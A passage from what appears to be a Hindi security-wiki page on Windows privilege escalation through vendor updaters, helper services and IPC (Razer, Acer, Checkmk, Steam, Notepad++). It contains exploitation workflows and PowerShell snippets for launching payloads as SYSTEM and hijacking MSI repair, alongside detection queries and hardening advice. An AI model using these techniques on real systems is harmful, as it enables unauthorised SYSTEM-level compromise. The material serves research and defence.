- प्लगइन अपने टास्क रनर तय कर सकते हैं। `Support\API_Support.dll` `CMD_Common_RunAMDVbFlashSetup = {05 03 01 08 01 00 03 03}` उपलब्ध कराता है और सीधे `API_Support.EX_Task::ExecuteTask()` को कॉल करता है, जिसमें **हस्ताक्षर की कोई पुष्टि नहीं होती** – कोई भी स्थानीय उपयोगकर्ता इसे `C:\Users\<user>\Desktop\payload.exe` की ओर इंगित कर सकता है और निश्चित रूप से SYSTEM के रूप में कोड चला सकता है।
- Wireshark से लूपबैक ट्रैफ़िक सूँघने या dnSpy में .NET बाइनरी का इंस्ट्रूमेंटेशन करने पर Component ↔ command की मैपिंग जल्दी पता चल जाती है; फिर कस्टम Go/Python क्लाइंट फ़्रेम दोबारा भेज सकते हैं।<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="acer-control-centre-named-pipes--impersonation-levels"></span>Acer Control Centre के नामित पाइप और प्रतिरूपण स्तर
- `ACCSvc.exe` (SYSTEM) `\\.\pipe\treadstone_service_LightMode` उपलब्ध कराता है, और इसकी discretionary ACL दूरस्थ क्लाइंटों (जैसे `\\TARGET\pipe\treadstone_service_LightMode`) को अनुमति देती है। फ़ाइल पथ के साथ कमांड ID `7` भेजने पर सेवा की प्रोसेस शुरू करने वाली रूटीन चलती है।
- क्लाइंट लाइब्रेरी arguments के साथ एक मैजिक टर्मिनेटर बाइट (113) को सीरियलाइज़ करती है। Frida/`TsDotNetLib` के ज़रिए डायनेमिक इंस्ट्रूमेंटेशन (इंस्ट्रूमेंटेशन के सुझावों के लिए [रिवर्सिंग टूल्स और बुनियादी तरीके](../../reversing/reversing-tools-basic-methods/README.md) देखें) दिखाता है कि नेटिव हैंडलर इस मान को `SECURITY_IMPERSONATION_LEVEL` और इंटेग्रिटी SID में बदलता है, फिर `CreateProcessAsUser` को कॉल करता है।
- 113 (`0x71`) को 114 (`0x72`) से बदलने पर सामान्य शाखा चलती है, जो पूरा SYSTEM टोकन बनाए रखती है और उच्च-इंटेग्रिटी SID (`S-1-16-12288`) सेट करती है। इसलिए शुरू की गई बाइनरी स्थानीय और दूसरे कंप्यूटर—दोनों पर बिना प्रतिबंध SYSTEM के रूप में चलती है।
- इसे इंस्टॉलर के उपलब्ध फ़्लैग (`Setup.exe -nocheck`) के साथ इस्तेमाल करके लैब VM पर भी ACC स्थापित करें और वेंडर हार्डवेयर के बिना पाइप को आज़माएँ।<sup>[[6]](#references)</sup>

ये IPC बग बताते हैं कि localhost सेवाओं में परस्पर प्रमाणीकरण (ALPC SIDs, `ImpersonationLevel=Impersonation` फ़िल्टर, टोकन फ़िल्टरिंग) लागू करना क्यों ज़रूरी है, और हर मॉड्यूल के “मनमानी बाइनरी चलाएँ” हेल्पर में साइनर की एकसमान जाँच क्यों होनी चाहिए।

---
## <span class="translation-source-anchor" id="3-comipc-elevator-helpers-backed-by-weak-user-mode-validation-razer-synapse-4"></span>3) कमज़ोर यूज़र-मोड सत्यापन पर आधारित COM/IPC “एलेवेटर” हेल्पर (Razer Synapse 4)

Razer Synapse 4 ने इस परिवार में एक और उपयोगी पैटर्न जोड़ा: कम विशेषाधिकार वाला उपयोगकर्ता `RzUtility.Elevator` के ज़रिए COM हेल्पर से कोई प्रोसेस लॉन्च करने का अनुरोध कर सकता है, जबकि भरोसे का निर्णय विशेषाधिकार-प्राप्त सीमा के भीतर मज़बूती से लागू करने के बजाय यूज़र-मोड DLL (`simple_service.dll`) को सौंप दिया जाता है।

देखा गया शोषण-पथ:
- COM ऑब्जेक्ट `RzUtility.Elevator` का इंस्टैंशिएशन करें।
- उन्नत विशेषाधिकारों के साथ लॉन्च का अनुरोध करने के लिए `LaunchProcessNoWait(<path>, "", 1)` को कॉल करें।
- सार्वजनिक PoC में, अनुरोध भेजने से पहले `simple_service.dll` के भीतर PE-सिग्नेचर गेट को पैच करके निष्क्रिय कर दिया जाता है, जिससे हमलावर की पसंद का कोई भी एक्ज़ीक्यूटेबल लॉन्च किया जा सकता है।<sup>[[6]](#references)[[10]](#references)</sup>

न्यूनतम PowerShell इन्वोकेशन:

```powershell
$com = New-Object -ComObject 'RzUtility.Elevator'
$com.LaunchProcessNoWait("C:\Users\Public\payload.exe", "", 1)
```

सामान्य निष्कर्ष: “हेल्पर” सुइट्स को रिवर्स करते समय केवल localhost TCP या नामित पाइप तक सीमित न रहें। `Elevator`, `Launcher`, `Updater` या `Utility` जैसे नामों वाली COM क्लासें खोजें, फिर जाँचें कि विशेषाधिकार-प्राप्त सेवा लक्ष्य बाइनरी को स्वयं सत्यापित करती है या केवल पैचेबल यूज़र-मोड क्लाइंट DLL द्वारा निकाले गए नतीजे पर भरोसा करती है। यह पैटर्न Razer तक सीमित नहीं है: ऐसा कोई भी विभाजित डिज़ाइन, जिसमें उच्च-विशेषाधिकार वाला ब्रोकर कम-विशेषाधिकार वाले पक्ष से मिली अनुमति/अस्वीकृति के निर्णय का उपयोग करता है, विशेषाधिकार-वृद्धि के संभावित हमले-क्षेत्र का उम्मीदवार है।


---
## <span class="translation-source-anchor" id="predictable-temp-script-execution-during-msi-repair-checkmk-agent--cve-2024-0670"></span>MSI रिपेयर के दौरान अनुमानित अस्थायी स्क्रिप्ट का निष्पादन (Checkmk Agent / CVE-2024-0670)

कुछ Windows एजेंट अब भी विशेषाधिकार-प्राप्त कार्रवाइयों को इस तरह लागू करते हैं कि `.cmd` नाम की अस्थायी फ़ाइल `C:\Windows\Temp` में लिखी जाती है और उसे `SYSTEM` के रूप में चलाया जाता है। अगर फ़ाइल का नाम अनुमानित हो और सेवा मौजूदा फ़ाइलों को सुरक्षित रूप से दोबारा न बनाए, तो कम विशेषाधिकार वाला उपयोगकर्ता भविष्य की अस्थायी फ़ाइल को पहले से **केवल-पढ़ने योग्य** बना सकता है और विशेषाधिकार-प्राप्त प्रोसेस से उसकी अपनी स्क्रिप्ट के बजाय हमलावर-नियंत्रित सामग्री चलवा सकता है।

कमज़ोर Checkmk Agent बिल्ड में देखा गया:
- अस्थायी फ़ाइल का पैटर्न: `cmk_all_<PID>_1.cmd`
- प्रभावित शाखाएँ: `2.0.0`, `2.1.0`, `2.2.0`
- ट्रिगर: कैश किए गए एजेंट पैकेज का MSI **रिपेयर** <sup>[[8]](#references)[[9]](#references)</sup>

व्यावहारिक वर्कफ़्लो:
1. मौजूदा प्रोसेस आईडी या चल रहे एजेंट PID से एक यथार्थवादी PID रेंज का अनुमान लगाएँ।
2. एक छोटा **ASCII** `.cmd` पेलोड लिखें (`Set-Content -Encoding Ascii` या `cmd.exe` रीडायरेक्शन का उपयोग करें; बैच फ़ाइलों के लिए UTF-16 PowerShell आउटपुट से बचें)।
3. संभावित रेंज में `C:\Windows\Temp\cmk_all_<PID>_1.cmd` की कई प्रतियाँ बनाएँ और हर फ़ाइल को केवल-पढ़ने योग्य चिह्नित करें।
4. कैश किए गए MSI का रिपेयर ट्रिगर करें, ताकि विशेषाधिकार-प्राप्त सेवा अस्थायी स्क्रिप्ट को फिर से बनाने का प्रयास करे और उसके बाद उसे चलाए।<sup>[[7]](#references)</sup>

```powershell
Set-Content -Path C:\ProgramData\payload.cmd -Encoding Ascii -Value "@echo off`nwhoami > C:\ProgramData\proof.txt"
1..10000 | ForEach-Object {
  Copy-Item C:\ProgramData\payload.cmd "C:\Windows\Temp\cmk_all_${_}_1.cmd"
  Set-ItemProperty "C:\Windows\Temp\cmk_all_${_}_1.cmd" -Name IsReadOnly -Value $true
}
```

अगर कमज़ोर उत्पाद Windows Installer के ज़रिए इंस्टॉल किया गया है, तो रिपेयर ट्रिगर करने से पहले `C:\Windows\Installer` के अंतर्गत बेतरतीब दिखने वाले कैश किए गए MSI को उसके उत्पाद नाम से जोड़ें:<sup>[[7]](#references)</sup>

```powershell
Get-ChildItem "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Installer\UserData\S-1-5-18\Products\*\InstallProperties" |
  ForEach-Object {
    $p = Get-ItemProperty $_.PSPath
    [PSCustomObject]@{Name=$p.DisplayName; Pkg=$p.LocalPackage}
  } | Where-Object Name -like "*Check MK Agent*"

msiexec /fa C:\Windows\Installer\<cached-agent>.msi
```

संचालन संबंधी टिप्पणियाँ:
- `qwinsta` तब उपयोगी होता है जब गैर-इंटरैक्टिव WinRM शेल से `msiexec /fa` विफल हो जाए और आपको यह समझना हो कि कोई मौजूदा डेस्कटॉप/डिस्कनेक्टेड सत्र मरम्मत को सही ढंग से शुरू कर सकता है या नहीं।<sup>[[7]](#references)</sup>
- यह तरीका अन्य एंडपॉइंट एजेंट और अपडेटर पर भी लागू होता है, जो **विश्व-लेखन योग्य स्थानों में अस्थायी स्क्रिप्ट रखते हैं और बाद में उन्हें SYSTEM के रूप में चलाते हैं**। अनुमान लगाने योग्य नामों, एक्सक्लूसिव क्रिएट की कमी और मांग पर शुरू किए जा सकने वाले मरम्मत/अपडेट प्रवाहों की जाँच करें।

### <span class="translation-source-anchor" id="interactive-installer-repair-and-privileged-console"></span>इंटरैक्टिव इंस्टॉलर मरम्मत और विशेषाधिकार-प्राप्त कंसोल

PDF24 Creator 11.15.1 MSI-मरम्मत के एक अलग जोखिम का उदाहरण है: मरम्मत के दौरान इसका प्रिंटर-इंस्टॉल कस्टम एक्शन SYSTEM अधिकारों के साथ एक दृश्यमान कंसोल शुरू कर सकता है। विक्रेता ने इस व्यवहार को ठीक करने के लिए 11.15.2 में MSI इंस्टॉलर बदल दिया। उत्पाद का पुराना संस्करण केवल शुरुआती जाँच का संकेत है। पंजीकृत या पहुँच योग्य MSI पैकेज, यह उपयोगकर्ता मरम्मत शुरू कर सकता है या नहीं, असुरक्षित कस्टम एक्शन और लॉग-फ़ाइल विलंब मौजूद हैं या नहीं, और इंटरैक्टिव डेस्कटॉप कंसोल दिखा सकता है या नहीं—इन सबकी जाँच करें। रिपोर्ट किए गए विलंब में `faxPrnInst.log` पर oplock का उपयोग किया गया था; सामान्य फ़ाइल-लेखन की अनुमति ही पहुँच की एकमात्र शर्त नहीं है। गैर-इंटरैक्टिव शेल, पहुँच से बाहर पैकेज या पैच किया हुआ इंस्टॉलर इस शृंखला को तोड़ सकता है। यह समस्या `AlwaysInstallElevated` पर निर्भर नहीं करती और अनुमान लगाने योग्य अस्थायी स्क्रिप्ट को बदलने से अलग है।

---
## <span class="translation-source-anchor" id="remote-supply-chain-hijack-via-weak-updater-validation-wingup--notepad"></span>कमज़ोर अपडेटर सत्यापन के ज़रिए रिमोट सप्लाई-चेन हाइजैक (WinGUp / Notepad++)

जून 2025 और दिसंबर 2025 के बीच, Notepad++ अपडेट प्रवाह के पीछे की होस्टिंग अवसंरचना से समझौता करने वाले हमलावरों ने चुने हुए पीड़ितों को चुनिंदा रूप से दुर्भावनापूर्ण मैनिफ़ेस्ट भेजे। पुराने WinGUp-आधारित अपडेटर अपडेट की प्रामाणिकता का पूरा सत्यापन नहीं करते थे, इसलिए एक दुर्भावनापूर्ण XML प्रतिक्रिया क्लाइंट को हमलावर-नियंत्रित URL पर भेज सकती थी। चूँकि क्लाइंट डाउनलोड किए गए इंस्टॉलर पर विश्वसनीय प्रमाणपत्र शृंखला और मान्य PE हस्ताक्षर—दोनों लागू किए बिना HTTPS सामग्री स्वीकार कर लेता था, इसलिए पीड़ितों ने ट्रोजनयुक्त NSIS `update.exe` डाउनलोड करके चलाया।<sup>[[12]](#references)[[13]](#references)</sup>

परिचालन प्रवाह (किसी स्थानीय एक्सप्लॉइट की आवश्यकता नहीं):
1. **अवसंरचना में अवरोध**: CDN/होस्टिंग से समझौता करें और अपडेट जाँच के जवाब में हमलावर का मेटाडेटा भेजें, जो किसी दुर्भावनापूर्ण डाउनलोड URL की ओर निर्देशित करता हो।
2. **ट्रोजनयुक्त NSIS**: इंस्टॉलर एक पेलोड डाउनलोड करके चलाता है और दो निष्पादन शृंखलाओं का दुरुपयोग करता है:
   - **अपना हस्ताक्षरित बाइनरी लाएँ + साइडलोडिंग**: हस्ताक्षरित Bitdefender `BluetoothService.exe` को बंडल करें और उसके खोज-पथ में दुर्भावनापूर्ण `log.dll` रखें। हस्ताक्षरित बाइनरी चलने पर Windows `log.dll` को साइडलोड करता है; यह Chrysalis बैकडोर को डिक्रिप्ट करके रिफ्लेक्टिव रूप से लोड करता है (स्टैटिक पहचान में बाधा डालने के लिए Warbird-संरक्षित + API हैशिंग)।
   - **स्क्रिप्टेड शेलकोड इंजेक्शन**: NSIS एक कंपाइल की गई Lua स्क्रिप्ट चलाता है, जो शेलकोड इंजेक्ट करने और Cobalt Strike Beacon स्थापित करने के लिए Win32 API (जैसे, `EnumWindowStationsW`) का उपयोग करती है।<sup>[[12]](#references)</sup>

किसी भी ऑटो-अपडेटर के लिए हार्डनिंग/पहचान संबंधी सीख:
- डाउनलोड किए गए इंस्टॉलर का **प्रमाणपत्र + हस्ताक्षर सत्यापन** अनिवार्य करें (विक्रेता के हस्ताक्षरकर्ता को पिन करें, मेल न खाने वाले CN/शृंखला को अस्वीकार करें) और अपडेट मैनिफ़ेस्ट पर भी हस्ताक्षर करें (जैसे, XMLDSig)। सत्यापन के बिना मैनिफ़ेस्ट-नियंत्रित रीडायरेक्ट रोकें।
- **BYO हस्ताक्षरित बाइनरी साइडलोडिंग** को डाउनलोड के बाद पहचान के संकेत के रूप में लें: तब अलर्ट करें जब किसी विक्रेता के हस्ताक्षरित EXE से उसके मानक इंस्टॉल पथ के बाहर के DLL नाम लोड हों (जैसे, Bitdefender द्वारा Temp/Downloads से `log.dll` लोड करना), और जब कोई अपडेटर अस्थायी स्थान से गैर-विक्रेता हस्ताक्षर वाले इंस्टॉलर रखे/चलाए।
- इस शृंखला में देखे गए **मैलवेयर-विशिष्ट आर्टिफ़ैक्ट** की निगरानी करें (सामान्य संकेतों के रूप में उपयोगी): म्यूटेक्स `Global\Jdhfv_1.0.1`, `gup.exe` द्वारा `%TEMP%` में असामान्य लेखन, और Lua-चालित शेलकोड इंजेक्शन चरण।
- Notepad++ ने v8.8.9 और उसके बाद WinGUp को मज़बूत करके जवाब दिया: लौटाए गए XML पर अब हस्ताक्षर होते हैं (XMLDSig), और नए बिल्ड केवल ट्रांसपोर्ट पर भरोसा करने के बजाय डाउनलोड किए गए इंस्टॉलर का प्रमाणपत्र + हस्ताक्षर सत्यापन अनिवार्य करते हैं।<sup>[[13]](#references)</sup>

<details>
<summary>Cortex XDR XQL – Bitdefender-हस्ताक्षरित EXE साइडलोडिंग <code>log.dll</code> (T1574.001)</summary>

```sql
// Identifies Bitdefender-signed processes loading log.dll outside vendor paths
config case_sensitive = false
| dataset = xdr_data
| fields actor_process_signature_vendor, actor_process_signature_product, action_module_path, actor_process_image_path, actor_process_image_sha256, agent_os_type, event_type, event_id, agent_hostname, _time, actor_process_image_name
| filter event_type = ENUM.LOAD_IMAGE and agent_os_type = ENUM.AGENT_OS_WINDOWS
| filter actor_process_signature_vendor contains "Bitdefender SRL" and action_module_path contains "log.dll"
| filter actor_process_image_path not contains "Program Files\\Bitdefender"
| filter not actor_process_image_name in ("eps.rmm64.exe", "downloader.exe", "installer.exe", "epconsole.exe", "EPHost.exe", "epintegrationservice.exe", "EPPowerConsole.exe", "epprotectedservice.exe", "DiscoverySrv.exe", "epsecurityservice.exe", "EPSecurityService.exe", "epupdateservice.exe", "testinitsigs.exe", "EPHost.Integrity.exe", "WatchDog.exe", "ProductAgentService.exe", "EPLowPrivilegeWorker.exe", "Product.Configuration.Tool.exe", "eps.rmm.exe")
```

</details>

<details>
<summary>Cortex XDR XQL – <code>gup.exe</code> गैर-Notepad++ इंस्टॉलर लॉन्च करना</summary>

```sql
config case_sensitive = false
| dataset = xdr_data
| filter event_type = ENUM.PROCESS and event_sub_type = ENUM.PROCESS_START and _product = "XDR agent" and _vendor = "PANW"
| filter lowercase(actor_process_image_name) = "gup.exe" and actor_process_signature_status not in (null, ENUM.UNSUPPORTED, ENUM.FAILED_TO_OBTAIN ) and action_process_signature_status not in (null, ENUM.UNSUPPORTED, ENUM.FAILED_TO_OBTAIN )
| filter lowercase(action_process_image_name) ~= "(npp[\.\d]+?installer)"
| filter action_process_signature_status != ENUM.SIGNED or lowercase(action_process_signature_vendor) != "notepad++"
```

</details>

ये पैटर्न ऐसे किसी भी updater पर लागू होते हैं जो अहस्ताक्षरित manifest स्वीकार करता है या इंस्टॉलर के हस्ताक्षरकर्ताओं को पिन करने में विफल रहता है—नेटवर्क हाइजैक + दुर्भावनापूर्ण इंस्टॉलर + BYO-हस्ताक्षरित साइडलोडिंग से “विश्वसनीय” अपडेट की आड़ में रिमोट कोड निष्पादन होता है।

### <span class="translation-source-anchor" id="notification-configuration-as-a-second-update-trigger"></span>दूसरे अपडेट ट्रिगर के रूप में सूचना कॉन्फ़िगरेशन

एक updater अलग-अलग रिमोट कॉन्फ़िगरेशन का उपयोग करके **कंटेंट तैयार कर सकता है और उसका निष्पादन शुरू कर सकता है**। इसके लिए कॉन्फ़िगरेशन या उनके प्रतिसादों पर नियंत्रण आवश्यक है; रिपोर्टों में यह नहीं बताया गया कि मूल सर्वर तक पहुँच कैसे प्राप्त की गई। AOMEI मामले में, `down_html.ini` ने एक आर्काइव URL, संस्करण (`thrid`) और MD5 (`Val`) चुना; हमलावर ने संस्करण बढ़ाया और URL तथा उससे मेल खाता चेकसम एक साथ बदल दिया। यह ऊपर वर्णित [मेटाडेटा ट्रस्ट-बाउंड्री की विफलता](#2-hijacking-the-update-channel-to-run-code-as-system) है। निष्पादन का अतिरिक्त रास्ता `Notifycfg.ini` था: इसने `ABNotify.exe` को WebView में स्थानीय `file:///` URL के ज़रिए निकाली गई `upgrade-now.html` लोड करने का निर्देश दिया। पेज ने अपने-आप पास की एक निष्पादन योग्य फ़ाइल पर नेविगेट किया, जिसे WebView ने सिस्टम शेल को सौंप दिया। चाइल्ड प्रोसेस को notifier के विशेषाधिकार विरासत में मिले; इससे उसे अपने-आप SYSTEM विशेषाधिकार नहीं मिले।<sup>[[17]](#references)[[18]](#references)</sup>

Google ने छेड़छाड़ की गई `Notifycfg.ini` की भी रिपोर्ट दी, जिसमें 35,000 से अधिक बार दोहराए गए डमी सेक्शन थे, जिन्होंने इस क्लाइंट की सामान्य संस्करण जाँच को पार कर दिया। रिपोर्ट किसी सामान्य parser bypass की पुष्टि नहीं करती। हमलावर ने पाँच से दस मिनट की अवधि के बाद रिमोट फ़ाइलें बहाल कर दीं, इसलिए केवल उन अवधियों के दौरान जाँच करने वाले क्लाइंटों को बदला हुआ कॉन्फ़िगरेशन मिला। इस सूचना चैनल में एक अलग [WebDAV/NTLM कोअर्शन प्रलोभन](../ntlm/places-to-steal-ntlm-creds.md#remote-notification-uris-for-webdav-ntlm-coercion) भी था, जिसके लिए आर्काइव को निष्पादित करना आवश्यक नहीं था।<sup>[[18]](#references)</sup>

---
## <span class="translation-source-anchor" id="shared-memory-bootstrap-into-privileged-service-ipc"></span>विशेषाधिकार-प्राप्त सेवा IPC में साझा-मेमोरी बूटस्ट्रैप

सिर्फ़ नामित पाइप की सूची बनाने तक सीमित न रहें। SYSTEM ब्रोकर कनेक्शन सेटअप के लिए एक अनुमतिशील नामित **फ़ाइल मैपिंग** उजागर कर सकता है, फिर अनुरोध करने वाली प्रक्रिया में अनाम पाइप हैंडल डुप्लिकेट कर सकता है। Steam के परीक्षण किए गए डिज़ाइन में, `Global\SteamClientService_SharedMemFile` और `Global\SteamClientService_SharedMemLock` क्लाइंट PID/इवेंट हैंडशेक का समन्वय करते हैं; सेवा दो पाइप हैंडल लौटाती है और इसके बाद लंबाई-उपसर्ग वाले अनुरोध `RunInterface` (`0x01`) का उपयोग करते हैं। मैपिंग DACL किसी भी इंटेग्रिटी स्तर के क्लाइंटों को अनुमति देता था। `steamclient64.dll` में मौजूद आंतरिक `CSteamServiceWin32` ऑब्जेक्ट एक व्यावहारिक क्लाइंट उपलब्ध कराता था: उसके बिल्ड-विशिष्ट ग्लोबल को खोजें, vtable स्लॉट 0 `Connect` को कॉल करें, फिर हैंडशेक को दोबारा लागू करने के बजाय इंटरफ़ेस मैप का उपयोग करें। IPC तक पहुँचना केवल एक पूर्वापेक्षा है; विशेषाधिकार-प्राप्त हैंडलर का भरोसे से जुड़ा निर्णय निर्धारित करता है कि विशेषाधिकार वृद्धि होगी या नहीं। <sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="signed-manifest-expands-into-a-stale-executable-allowlist"></span>हस्ताक्षरित manifest से पुरानी निष्पादन योग्य allowlist बनती है

`IClientInstallUtils::AddInstallScriptToWhiteList` (स्लॉट 21) हस्ताक्षरित VDF के `kvsignatures` की पुष्टि करता है, लेकिन अपरिवर्तनीय फ़ाइल पहचान के बजाय **विस्तारित निष्पादन योग्य पाथनेम** दर्ज करता है। `%INSTALLDIR%\Binaries\Prerequisites\vcredist_x86_vs2008sp1.exe` जैसी हस्ताक्षरित `Run Process` प्रविष्टि के साथ, उपयोगकर्ता द्वारा लिखे जा सकने वाले `%INSTALLDIR%` की आपूर्ति करें। उस सटीक विस्तारित पाथ पर एक प्रतिस्थापन निष्पादन योग्य फ़ाइल रखें, फिर अहस्ताक्षरित VDF के साथ `RunInstallScript` (स्लॉट 22) कॉल करें, जिसमें `Process 1` में allowlist किया गया पाथ दिया गया हो। एंट्री हस्ताक्षरित स्क्रिप्ट के निष्पादन के बाद भी सेवा पुनः शुरू होने तक बनी रहती है; रिपोर्ट किए गए कार्यान्वयन में SYSTEM लॉन्च से पहले फ़ाइल का दोबारा सत्यापन नहीं होता। रखी गई फ़ाइल का नाम वास्तविक हस्ताक्षरित एंट्री से मिलाएँ, केवल पूर्वापेक्षा की श्रेणी से नहीं। <sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="module-manager-child-process-bypasses-the-direct-load-signature-check"></span>मॉड्यूल-मैनेजर की चाइल्ड प्रक्रिया सीधे लोड करने की हस्ताक्षर-जाँच को बायपास करती है

`IClientModuleManager::LoadModule` (स्लॉट 0) मॉड्यूल बाइट्स स्वीकार करता है, जब दिया गया ID उनके CRC32 से मेल खाता है। `CallFunctionAsync` (स्लॉट 3) में `flags & 8` देने पर सीधे रिफ्लेक्टिव-लोड शाखा के बजाय **चाइल्ड-प्रोसेस** शाखा चुनी जाती है, जिसमें Valve हस्ताक्षर सत्यापित होता है। सेवा `legacycompat\servicecall_<CRC>.dll` लिखती है और इंस्टॉलेशन डायरेक्टरी से `legacycompat\steamservice.exe /runfunc ...` लॉन्च करती है। यदि उस डायरेक्टरी में उपयोगकर्ता लिख सकता है, तो दिए गए बाद वाले पथ पर एक एक्ज़ीक्यूटेबल रखें, CRC से मेल खाने वाला कोई भी अस्थायी मॉड्यूल लोड करें, और बिट 3 सेट करके एसिंक्रोनस मेथड कॉल करें। रिपोर्ट किए गए बिल्ड में चाइल्ड एक्ज़ीक्यूटेबल और डिस्क पर लिखी DLL का प्रमाणीकरण नहीं किया गया था। मॉड्यूल का स्वयं काम करने वाला पेलोड होना ज़रूरी नहीं: बदला हुआ चाइल्ड एक्ज़ीक्यूटेबल ही SYSTEM के रूप में चलता है। <sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="catalog-member-checks-before-privileged-driver-installation"></span>विशेषाधिकारयुक्त ड्राइवर इंस्टॉलेशन से पहले कैटलॉग-सदस्यता की जाँच

ड्राइवर-इंस्टॉल ब्रोकर के लिए जाँचें कि उसका कैटलॉग सत्यापन **इंस्टॉलर को दी गई सटीक INF फ़ाइल** से बँधा है या नहीं। रिपोर्ट किए गए `InstallVrLinkDongleDriver` पथ में, `WinVerifyTrust` कैटलॉग का सत्यापन करता है और `CryptCATAdminCalcHashFromFileHandle` कॉलर द्वारा दी गई डायरेक्टरी में *कम-से-कम एक* मेल खाने वाली फ़ाइल खोजता है, लेकिन इसके बाद सेवा `pnputil /add-driver ... /install` को `netrtwlanuval.inf` पर चलाती है, बिना यह स्थापित किए कि यह INF इच्छित कैटलॉग-सदस्य है। साधारण या आर्किटेक्चर-विशिष्ट डायरेक्टरी स्वीकार की जाती है। इसलिए किसी भी मेल खाने वाली डायरेक्टरी-सदस्य वाली हस्ताक्षरित कैटलॉग कमज़ोर सेवा-जाँच में पास हो सकती है, भले ही विशेषाधिकारयुक्त इंस्टॉलर को दी गई INF फ़ाइल अलग हो। यह न मानें कि इससे अकेले Windows की ड्राइवर-हस्ताक्षर नीति निष्प्रभावी हो जाती है: सफल इंस्टॉलेशन अब भी बदले गए पैकेज और होस्ट नीति पर निर्भर करता है। <sup>[[19]](#references)[[20]](#references)</sup>

सेवा `pnputil` द्वारा INF खोलने से पहले अपने सत्यापन हैंडल छोड़ देती है, जिससे एक [TOCTOU अंतराल](#1-toctou-inside-updater-copyexecute-paths-msi-center-cmd_autoupdatesdk) बनता है; यहाँ निष्पादन योग्य अपडेट के बजाय ड्राइवर-इंस्टॉलेशन सिंक है। जाँच और इंस्टॉलर द्वारा फ़ाइल खोलने के बीच बदलाव करने के लिए oplock का समय तय किया जा सकता है। यही IPC, अलग सहमति-पूर्वापेक्षाओं के अंतर्गत [सुरक्षित डेस्कटॉप पर इनपुट फ़ॉरवर्डिंग](../authentication-credentials-uac-and-efs/uac-user-account-control.md#secure-desktop-input-forwarded-through-a-writable-shared-memory-ring) भी उपलब्ध कराता है। <sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ
- [1] [सुरक्षा सलाह – Windows के लिए Netskope Client – दुष्ट सर्वर के माध्यम से स्थानीय विशेषाधिकार वृद्धि (CVE-2025-0309)](https://blog.amberwolf.com/blog/2025/august/advisory---netskope-client-for-windows---local-privilege-escalation-via-rogue-server/)
- [2] [Netskope सुरक्षा सलाह NSKPSA-2025-002](https://www.netskope.com/resources/netskope-resources/netskope-security-advisory-nskpsa-2025-002)
- [3] [NachoVPN – Netskope प्लगइन](https://github.com/AmberWolfCyber/NachoVPN)
- [4] [UpSkope – Netskope IPC क्लाइंट/एक्सप्लॉइट](https://github.com/AmberWolfCyber/UpSkope)
- [5] [NVD – CVE-2025-0309](https://nvd.nist.gov/vuln/detail/CVE-2025-0309)
- [6] [SensePost – ASUS DriverHub, MSI Center, Acer Control Centre और Razer Synapse 4 को हैक करना](https://sensepost.com/blog/2025/pwning-asus-driverhub-msi-center-acer-control-centre-and-razer-synapse-4/)
- [7] [0xdf – HTB: NanoCorp](https://0xdf.gitlab.io/2026/06/20/htb-nanocorp.html)
- [8] [SEC Consult – Checkmk Agent में लिखने योग्य फ़ाइलों के ज़रिए स्थानीय विशेषाधिकार वृद्धि](https://sec-consult.com/vulnerability-lab/advisory/local-privilege-escalation-via-writable-files-in-checkmk-agent/)
- [9] [Checkmk Werk #16361 – Windows एजेंट में विशेषाधिकार वृद्धि](https://checkmk.com/werk/16361)
- [10] [sensepost/bloatware-pwn के PoC](https://github.com/sensepost/bloatware-pwn)
- [11] [CyberArk PipeViewer](https://github.com/cyberark/PipeViewer)
- [12] [Unit 42 – राष्ट्र-राज्य के हमलावरों ने Notepad++ की आपूर्ति शृंखला का शोषण किया](https://unit42.paloaltonetworks.com/notepad-infrastructure-compromise/)
- [13] [Notepad++ – हाइजैक किए गए बुनियादी ढाँचे की घटना पर अपडेट](https://notepad-plus-plus.org/news/hijacked-incident-info-update/)
- [14] [AmberWolf – Windows के लिए Netskope Client में CVE-2025-0309 के फ़िक्स को बायपास करना](https://blog.amberwolf.com/blog/2026/march/patch-bypass---netskope-client-for-windows---local-privilege-escalation-via-rogue-server/)
- [15] [Atredis – Lenovo Vantage में विशेषाधिकार वृद्धि से जुड़ी खामियों का पता लगाना](https://www.atredis.com/blog/2025/7/7/uncovering-privilege-escalation-bugs-in-lenovo-vantage)
- [16] [Quarkslab – MyReport Updater: gRPC से SYSTEM तक](https://blog.quarkslab.com/myreport-updater-from-grpc-to-system.html)
- [17] [ManageEngine Threat Analysis Lab – AOMEI Backupper की आपूर्ति शृंखला में सेंध](https://www.manageengine.com/threat-analysis-lab/aomei-backupper-supply-chain-compromise.html)
- [18] [Google Threat Intelligence Group और Mandiant – अस्थायी आपूर्ति शृंखला में छेड़छाड़ की जाँच](https://cloud.google.com/blog/topics/threat-intelligence/investigating-ephemeral-supply-chain-tampering)
- [19] [Atredis – वाल्व को मोड़ना](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [20] [Atredis – वाल्व को मोड़ने के PoCs](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
